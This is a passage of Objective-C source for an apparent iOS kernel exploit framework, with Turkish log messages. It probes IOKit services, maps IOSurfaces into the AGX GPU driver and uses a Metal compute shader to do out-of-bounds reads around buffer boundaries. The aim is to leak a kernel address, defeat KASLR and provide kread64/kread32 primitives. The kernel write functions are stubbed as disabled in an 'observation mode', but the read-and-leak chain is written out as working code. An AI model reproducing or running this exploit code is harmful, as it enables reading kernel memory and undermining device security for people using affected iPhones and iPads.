        io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching(services[i]));
        if (!s) {
            observer_log(@"[Matrix:svc=%s] servis bulunamadi", services[i]);
            continue;
        }

        io_connect_t c = 0;
        kern_return_t okr = IOServiceOpen(s, mach_task_self(), 0, &c);
        uint64_t scOut[2] = {0};
        uint32_t scCnt = 2;
        uint8_t stOut[128] = {0};
        size_t stSz = sizeof(stOut);
        kern_return_t ckr = (okr == KERN_SUCCESS && c)
            ? IOConnectCallMethod(c, 0, NULL, 0, NULL, 0, scOut, &scCnt, stOut, &stSz)
            : okr;

        uint64_t st0 = 0, st1 = 0;
        memcpy(&st0, stOut + 0, sizeof(st0));
        memcpy(&st1, stOut + 8, sizeof(st1));

        observer_log(@"[Matrix:svc=%s] openKr=0x%x sel0Kr=0x%x sc=[0x%llx,0x%llx] st=[0x%llx,0x%llx] stSz=0x%zx",
                     services[i], okr, ckr, scOut[0], scOut[1], st0, st1, stSz);

        if (c) IOServiceClose(c);
        IOObjectRelease(s);
    }

    if (!surfConn) return;

    surface_matrix_spec_t specs[] = {
        { "BGRA_64x64_auto",  64,  64, 4, 0,     1111970369 },
        { "BGRA_64x64_4k",    64,  64, 4, 4096,  1111970369 },
        { "RGBA_128x64_auto", 128, 64, 4, 0,     1380401751 },
        { "RAW8_256x16_auto", 256, 16, 1, 0,     1278226488 }
    };

    for (size_t idx = 0; idx < sizeof(specs) / sizeof(specs[0]); idx++) {
        surface_matrix_spec_t sp = specs[idx];
        NSString *xml = build_matrix_surface_xml(sp);
        kern_return_t cKr = KERN_FAILURE;
        uint32_t sid = create_surface(surfConn, xml, &cKr);
        size_t allocSz = 0;
        uint64_t bprVal = 0;
        uint64_t pfVal = 0;

        if (sid) {
            IOSurfaceRef surf = IOSurfaceLookup(sid);
            if (surf) {
                allocSz = IOSurfaceGetAllocSize(surf);
                bprVal = (uint64_t)IOSurfaceGetBytesPerRow(surf);
                pfVal = (uint64_t)IOSurfaceGetPixelFormat(surf);
                CFRelease(surf);
            }
        }

        observer_log(@"[Matrix:surf=%s] sid=%u cKr=0x%x alloc=0x%zx bpr=0x%llx pf=0x%llx",
                     sp.label, sid, cKr, allocSz, (unsigned long long)bprVal, (unsigned long long)pfVal);
    }
}
#endif

static void probe_alt_service_queries(void) {
    const char *svcNames[] = { "IOMobileFramebuffer", "AppleJPEGDriver" };
    for (size_t i = 0; i < sizeof(svcNames) / sizeof(svcNames[0]); i++) {
        io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching(svcNames[i]));
        if (!s) continue;

        io_connect_t c = 0;
        kern_return_t okr = IOServiceOpen(s, mach_task_self(), 0, &c);
        if (okr == KERN_SUCCESS && c) {
            uint64_t attrVal = 0;
            kern_return_t akr = query_connect_attr_stub(c, "IOMFB_capability", &attrVal);
            observer_log(@"[AltQuery:%s] GetAttr(IOMFB_capability) kr=0x%x val=0x%llx",
                         svcNames[i], akr, attrVal);

            uint64_t scalarOut[2] = {0};
            uint32_t scalarOutCnt = 2;
            uint8_t structOut[128] = {0};
            size_t structOutSz = sizeof(structOut);
            kern_return_t ckr = IOConnectCallMethod(c, 0, NULL, 0, NULL, 0,
                                                      scalarOut, &scalarOutCnt,
                                                      structOut, &structOutSz);
            observer_log(@"[AltQuery:%s] sel0 kr=0x%x s=[0x%llx,0x%llx] st=[0x%llx,0x%llx] sz=0x%zx",
                         svcNames[i], ckr, scalarOut[0], scalarOut[1],
                         *(uint64_t *)(structOut + 0), *(uint64_t *)(structOut + 8), structOutSz);

            IOServiceClose(c);
        }
        IOObjectRelease(s);
    }

#if OBSERVER_DEEP_PROBE_ENABLED
    probe_jpeg_registry_and_extra_structs();
#endif
}

static bool create_read_pipeline(void) {
    if (!gDev) return false;

    NSString *src =
        @"#include <metal_stdlib>\n"
        "using namespace metal;\n"
        "kernel void rd64(device ulong *buf [[buffer(0)]],\n"
        "                 device ulong *out [[buffer(1)]],\n"
        "                 constant long &delta [[buffer(2)]]) {\n"
        "  out[0] = buf[delta / 8];\n"
        "}\n";

    NSError *err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) {
        observer_log(@"Metal library hatasi: %@", err);
        return false;
    }

    id<MTLFunction> rd64Func = [lib newFunctionWithName:@"rd64"];
    if (!rd64Func) return false;

    gRd64Pso = [gDev newComputePipelineStateWithFunction:rd64Func error:&err];
    if (!gRd64Pso) return false;

    gScratchOutBuf = [gDev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    return (gScratchOutBuf != nil);
}

static uint64_t raw_gpu_read64_on_buf(id<MTLBuffer> buf, int64_t delta, bool *out_ok) {
    if (out_ok) *out_ok = false;
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;
    if (!pp_validate_gpu_offset(delta)) {
        observer_log(@"Gecersiz/pencere disi delta engellendi: 0x%llx", (long long)delta);
        return 0;
    }

    @autoreleasepool {
        id<MTLCommandBuffer> cb = [gQueue commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];

        [enc setComputePipelineState:gRd64Pso];
        [enc setBuffer:buf offset:0 atIndex:0];
        [enc setBuffer:gScratchOutBuf offset:0 atIndex:1];
        [enc setBytes:&delta length:sizeof(delta) atIndex:2];
        [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];

        [cb commit];
        [cb waitUntilCompleted];

        if (cb.status == MTLCommandBufferStatusError || !gScratchOutBuf.contents) {
            return 0;
        }

        uint64_t value = 0;
        memcpy(&value, gScratchOutBuf.contents, sizeof(value));
        if (out_ok) *out_ok = true;
        return value;
    }
}

static uint64_t scan_window_deltas(id<MTLBuffer> buf, void *cpuBase, size_t allocSize, uint64_t span) {
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    int64_t baseDeltas[] = {
        0x0LL, 0x8LL, 0x10LL, 0x40LL, 0x100LL, 0x1000LL, 0x4000LL, 0x10000LL,
        0x3fff8LL, 0x40000LL, 0x40008LL, 0x40040LL, 0x40100LL, 0x41000LL,
        0x50000LL, 0x80000LL, 0x100000LL, 0x180000LL, 0x200000LL, 0x300000LL,
        0x3ffff8LL
    };
    int64_t boundaryOffsets[] = {
        -0x10LL, -0x8LL, 0x0LL, 0x8LL, 0x10LL, 0x40LL, 0x100LL, 0x1000LL, 0x4000LL, 0x10000LL
    };

    int64_t combined[64] = {0};
    size_t totalCnt = 0;

    for (size_t i = 0; i < sizeof(baseDeltas) / sizeof(baseDeltas[0]); i++) {
        int64_t cand = baseDeltas[i];
        bool dup = false;
        for (size_t k = 0; k < totalCnt; k++) {
            if (combined[k] == cand) { dup = true; break; }
        }
        if (!dup && totalCnt < 64) combined[totalCnt++] = cand;
    }

    int64_t anchors[2] = { (int64_t)allocSize, (int64_t)span };
    for (size_t a = 0; a < 2; a++) {
        if (anchors[a] <= 0) continue;
        for (size_t b = 0; b < sizeof(boundaryOffsets) / sizeof(boundaryOffsets[0]); b++) {
            int64_t cand = anchors[a] + boundaryOffsets[b];
            if (cand < 0 || !pp_validate_gpu_offset(cand)) continue;
            bool dup = false;
            for (size_t k = 0; k < totalCnt; k++) {
                if (combined[k] == cand) { dup = true; break; }
            }
            if (!dup && totalCnt < 64) combined[totalCnt++] = cand;
        }
    }

    uint64_t leakedKva = 0;
    uint64_t nonZeroCount = 0;

    for (size_t i = 0; i < totalCnt; i++) {
        int64_t d = combined[i];
        bool ok = false;
        uint64_t gpuVal = raw_gpu_read64_on_buf(buf, d, &ok);
        bool inCpuBounds = (cpuBase != NULL && d >= 0 && (size_t)d + sizeof(uint64_t) <= allocSize);
        uint64_t cpuVal = 0;
        if (inCpuBounds) {
            memcpy(&cpuVal, (uint8_t *)cpuBase + d, sizeof(cpuVal));
        }
        uint64_t kvaCand = extract_kva_candidate(gpuVal);
        if (kvaCand != 0 && leakedKva == 0) {
            leakedKva = kvaCand;
        }
        if (gpuVal != 0) {
            nonZeroCount++;
        }

        observer_log(@"[DeltaScan:0x%llx] inBounds=%d ok=%d gpu=0x%llx cpu=0x%llx kvaCand=0x%llx",
                     (long long)d, inCpuBounds ? 1 : 0, ok ? 1 : 0, gpuVal, cpuVal, kvaCand);
    }

    observer_log(@"[DeltaScanSummary] count=%zu nonZeroCount=%llu leakedKva=0x%llx",
                 totalCnt, (unsigned long long)nonZeroCount, (unsigned long long)leakedKva);
    return leakedKva;
}

static uint64_t scan_boundary_neighbors(id<MTLBuffer> buf, void *cpuBase, size_t allocSize, uint64_t span) {
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    int64_t fineOffsets[] = {
        -0x40LL, -0x20LL, -0x18LL, -0x10LL, -0x8LL,
         0x0LL,   0x8LL,   0x10LL,  0x18LL,  0x20LL,  0x40LL,
         0x80LL,  0x100LL, 0x200LL, 0x400LL, 0x1000LL
    };

    uint64_t anchors[2] = { (uint64_t)allocSize, span };
    uint64_t leakedKva = 0;
    uint64_t nonZeroCount = 0;
    size_t probed = 0;

    for (size_t a = 0; a < 2; a++) {
        if (anchors[a] == 0) continue;
        for (size_t i = 0; i < sizeof(fineOffsets) / sizeof(fineOffsets[0]); i++) {
            int64_t d = (int64_t)anchors[a] + fineOffsets[i];
            if (d < 0 || !pp_validate_gpu_offset(d)) continue;

            bool ok = false;
            uint64_t gpuVal = raw_gpu_read64_on_buf(buf, d, &ok);
            bool inCpuBounds = (cpuBase != NULL && (uint64_t)d + sizeof(uint64_t) <= allocSize);
            uint64_t cpuVal = 0;
            if (inCpuBounds) {
                memcpy(&cpuVal, (uint8_t *)cpuBase + d, sizeof(cpuVal));
            }

            uint64_t kvaCand = extract_kva_candidate(gpuVal);
            if (kvaCand != 0 && leakedKva == 0) {
                leakedKva = kvaCand;
            }
            if (gpuVal != 0) {
                nonZeroCount++;
            }
            probed++;

            if (gpuVal != 0 || kvaCand != 0 || fineOffsets[i] == -0x8LL || fineOffsets[i] == 0x0LL || fineOffsets[i] == 0x8LL) {
                observer_log(@"[BndScan:anc=%zu:d=0x%llx] inBounds=%d ok=%d gpu=0x%llx cpu=0x%llx kvaCand=0x%llx",
                             a, (long long)d, inCpuBounds ? 1 : 0, ok ? 1 : 0, gpuVal, cpuVal, kvaCand);
            }
        }
    }

    observer_log(@"[BndScanSummary] probed=%zu nonZeroCount=%llu leakedKva=0x%llx",
                 probed, (unsigned long long)nonZeroCount, (unsigned long long)leakedKva);
    return leakedKva;
}

static void run_custom_provider_smoke_test(void) {
    if (gCustomProvider == NULL || gCustomProvider->kread64 == NULL) return;
    uint64_t probeAddr = (gKernelBase != 0) ? gKernelBase : kMockKernelBase;
    uint64_t val64 = kread64(probeAddr);
    uint32_t val32_lo = kread32(probeAddr);
    uint32_t val32_hi = kread32(probeAddr + 0x4ULL);
    observer_log(@"[ProviderTest] addr=0x%llx kread64=0x%llx kread32(+0)=0x%x kread32(+4)=0x%x",
                 (unsigned long long)probeAddr,
                 (unsigned long long)val64,
                 val32_lo,
                 val32_hi);
}

int krw_init(void) {
    sync_mock_provider_state();

    if (gKernelBase != 0 && verify_kernel_va_range(gKernelBase)) return KRW_SUCCESS;

    if (gCustomProvider != NULL && gCustomProvider->init != NULL) {
        observer_log(@"Ozel krw_provider aktif; provider->init cagriliyor.");
        uint64_t kbase = 0;
        uint64_t kslide = 0;
        int ret = gCustomProvider->init(&kbase, &kslide);
        if (ret != KRW_SUCCESS) return ret;
        if (!verify_kernel_va_range(kbase)) {
            if (gCustomProvider->cleanup) gCustomProvider->cleanup();
            return KRW_ERR_NO_KVA_LEAK;
        }
        gKernelBase = kbase;
        gKernelSlide = kslide;
        gAgxVa = kbase;
        observer_log(@"Ozel krw_provider hazir: KBase=0x%llx KSlide=0x%llx",
                     (unsigned long long)gKernelBase, (unsigned long long)gKernelSlide);
        run_custom_provider_smoke_test();
        audit_candidate_addresses();
        return KRW_SUCCESS;
    }

    audit_candidate_addresses();
    probe_alt_service_queries();

#if OBSERVER_EXHAUSTIVE_SCAN_ENABLED
    probe_all_services_exhaustive();
#endif

#if OBSERVER_FULL_SWEEP_ENABLED
    probe_every_service_and_param();
#endif

    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        observer_log(@"IOSurfaceRoot servisi bulunamadi.");
        return KRW_ERR_SERVICE_NOT_FOUND;
    }

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &gConn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        observer_log(@"IOSurfaceRoot IOServiceOpen basarisiz: kr=0x%x", kr);
        return KRW_ERR_OPEN_FAILED;
    }

#if OBSERVER_SURFACE_MATRIX_ENABLED
    probe_iokit_interface_matrix(gConn);
#endif

    kern_return_t surfKr = KERN_SUCCESS;
    gCtrlSid = create_surface(gConn, normal_xml(), &surfKr);
    observer_log(@"Kontrol yuzey sid=%u kr=0x%x", gCtrlSid, surfKr);
    if (!gCtrlSid) {
        return KRW_ERR_SURFACE_CREATE;
    }

#if OBSERVER_DEEP_PROBE_ENABLED
    probe_agx_type1_selectors_and_cmds(gCtrlSid);
#endif

    gDev = MTLCreateSystemDefaultDevice();
    gQueue = [gDev newCommandQueue];
    if (!gDev || !gQueue || !create_read_pipeline()) {
        observer_log(@"Metal pipeline/device olusturulamadi.");
        return KRW_ERR_METAL;
    }

    surface_variant_t variants[] = {
        { "BGRA_64x64_4k",    64,   64,  4, 4096,  1111970369 },
        { "BGRA_128x128_8k",  128,  128, 4, 8192,  1111970369 },
        { "BGRA_256x256_16k", 256,  256, 4, 16384, 1111970369 },
        { "RGBA_128x64_auto", 128,  64,  4, 0,     1380401751 },
        { "RGBA_256x64_8k",   256,  64,  4, 8192,  1380401751 },
        { "RAW8_256x16_auto", 256,  16,  1, 0,     1278226488 },
        { "RAW8_512x32_4k",   512,  32,  1, 4096,  1278226488 },
        { "ARGB_64x128_4k",   64,   128, 4, 4096,  1095911234 }
    };
    int activeVariantMode = 0;
    uint64_t foundKva = 0;

    for (size_t i = 0; i < sizeof(variants) / sizeof(variants[0]); i++) {
        surface_variant_t var = variants[i];
        NSString *xml = build_surface_xml_variant(var, activeVariantMode);
        kern_return_t vKr = KERN_FAILURE;
        uint32_t sid = create_surface(gConn, xml, &vKr);
        if (!sid) {
            observer_log(@"[F1OOB:tag=%s:mode=%d:%lldx%lld:bpr=%lld] sid=0 vKr=0x%x",
                         var.tag, activeVariantMode, (long long)var.width,
                         (long long)var.height, (long long)var.bytesPerRow, vKr);
            continue;
        }

        IOSurfaceRef s = IOSurfaceLookup(sid);
        if (!s) {
            observer_log(@"[F1OOB:tag=%s:mode=%d:%lldx%lld:bpr=%lld] sid=%u lookup basarisiz",
                         var.tag, activeVariantMode, (long long)var.width,
                         (long long)var.height, (long long)var.bytesPerRow, sid);
            continue;
        }

        void *base = IOSurfaceGetBaseAddress(s);
        size_t alloc = IOSurfaceGetAllocSize(s);
        if (!base || alloc == 0) {
            CFRelease(s);
            continue;
        }

        io_connect_t ac = 0;
        uint64_t span = 0;
        uint64_t mapKvaCand = 0;
        kern_return_t mapKr = KERN_FAILURE;
        uint64_t ga = agx_map_sid(sid, &ac, &span, &mapKvaCand, &mapKr);

        observer_log(@"[F1OOB:tag=%s:mode=%d:%lldx%lld:bpr=%lld] sid=%u vKr=0x%x alloc=0x%zx ga=0x%llx span=0x%llx mapKr=0x%x",
                     var.tag, activeVariantMode, (long long)var.width,
                     (long long)var.height, (long long)var.bytesPerRow,
                     sid, vKr, alloc, ga, span, mapKr);

        uint64_t cand = (mapKvaCand != 0) ? mapKvaCand : extract_kva_candidate(ga);
        if (cand != 0 && foundKva == 0) {
            foundKva = cand;
        }

        id<MTLBuffer> tmpBuf = nil;
        if (ga != 0) {
            tmpBuf = [gDev newBufferWithBytesNoCopy:base
                                             length:alloc
                                            options:MTLResourceStorageModeShared
                                        deallocator:nil];
        }

        if (ga != 0 && tmpBuf && alloc >= sizeof(uint64_t)) {
            uint64_t pattern = 0x4142434445464748ULL;
            memcpy(base, &pattern, sizeof(pattern));
            bool rdOk = false;
            uint64_t gpuVal0 = raw_gpu_read64_on_buf(tmpBuf, 0, &rdOk);
            uint64_t cpuVal0 = 0;
            memcpy(&cpuVal0, base, sizeof(cpuVal0));
            observer_log(@"[F1OOB:sid=%u:tag=%s] rd64(delta=0) desen testi: ok=%d gpuVal=0x%llx cpuVal=0x%llx",
                         sid, var.tag, rdOk ? 1 : 0, gpuVal0, cpuVal0);

            uint64_t scannedKva = scan_window_deltas(tmpBuf, base, alloc, span);
            if (foundKva == 0 && scannedKva != 0) {
                foundKva = scannedKva;
            }

            uint64_t bndKva = scan_boundary_neighbors(tmpBuf, base, alloc, span);
            if (foundKva == 0 && bndKva != 0) {
                foundKva = bndKva;
            }
        }

        if (gSurf) CFRelease(gSurf);
        if (gAgxConn) IOServiceClose(gAgxConn);
        gSurf = s;
        gF1Sid = sid;
        gF1Buf = tmpBuf;
        gAgxConn = ac;
        gRawGpuVa = ga;
        gAgxSpan = span;

        if (verify_kernel_va_range(foundKva)) {
            gKernelBase = foundKva;
            gAgxVa = foundKva;
            return KRW_SUCCESS;
        }
    }

    return KRW_ERR_NO_KVA_LEAK;
}

uint64_t kread64(uint64_t kaddr) {
    if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL) {
        if (!pp_validate_kernel_address(kaddr)) return 0;
        if (!pp_acquire_execution_lock()) return 0;
        uint64_t val = gCustomProvider->kread64(kaddr);
        pp_release_execution_lock();
        return val;
    }

    if (!gF1Buf || !gRd64Pso || !gQueue || gAgxVa == 0) return 0;
    if (!pp_validate_kernel_address(kaddr)) return 0;
    if (!pp_acquire_execution_lock()) return 0;

    int64_t delta = (int64_t)(kaddr - gAgxVa);
    bool ok = false;
    uint64_t value = raw_gpu_read64_on_buf(gF1Buf, delta, &ok);

    pp_release_execution_lock();
    return ok ? value : 0;
}

bool kwrite64(uint64_t kaddr, uint64_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gozlem modunda kwrite64 engellendi.");
    return false;
}

uint32_t kread32(uint64_t kaddr) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t val64 = kread64(aligned);
    return (kaddr & 0x4ULL) ? (uint32_t)(val64 >> 32) : (uint32_t)(val64 & 0xFFFFFFFFULL);
}

bool kwrite32(uint64_t kaddr, uint32_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gozlem modunda kwrite32 engellendi.");
    return false;
}

void krw_cleanup(void) {
    if (gCustomProvider != NULL && gCustomProvider->cleanup != NULL) {
        gCustomProvider->cleanup();
    }

    if (gSurf) {
        CFRelease(gSurf);
        gSurf = NULL;
    }
    gScratchOutBuf = nil;
    gF1Buf = nil;
    gRd64Pso = nil;
    gQueue = nil;
    gDev = nil;

    if (gAgxConn) {
        IOServiceClose(gAgxConn);
        gAgxConn = 0;
    }
    if (gConn) {
        IOServiceClose(gConn);
        gConn = 0;
    }
    gCtrlSid = 0;
    gF1Sid = 0;
    gAgxVa = 0;
    gRawGpuVa = 0;
    gAgxSpan = 0;
    gKernelBase = 0;
    gKernelSlide = 0;
}
